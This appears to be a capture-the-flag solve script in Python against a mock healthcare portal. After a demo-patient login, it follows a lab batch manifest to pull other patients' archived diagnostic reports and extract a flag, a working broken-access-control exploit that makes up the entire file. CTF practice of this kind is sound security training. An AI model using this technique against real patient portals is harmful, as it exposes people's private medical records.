import requests, time, re
B="https://carelink.ctf.schlisa.org"
s=requests.Session()
def g(p,**k):
    time.sleep(1.1); r=s.request(k.pop('m','GET'),B+p,**k); r.raise_for_status(); return r.json()
t=g("/api/login",m="POST",json={"username":"alex.demo","password":"PatientDemo!2026"})["access_token"]
s.headers["Authorization"]="Bearer "+t
pt=g("/api/me")["patient"].split("/")[1]
rep=g(f"/fhir/DiagnosticReport?patient={pt}")["entry"][0]["resource"]
batch=rep["extension"][0]["valueString"]
man=g(f"/api/lab/batches/{batch}/manifest")
for it in man["items"]:
    if it["report"].endswith(rep["id"]): continue
    h=g(it["archive"])
    print(it["archive"], h["subject"]["reference"])
    m=re.search(r"LISATHON\{[^}]+\}", h.get("conclusion",""))
    if m: print(m.group(0)); open("flag.txt","w").write(m.group(0)+"\n"); break
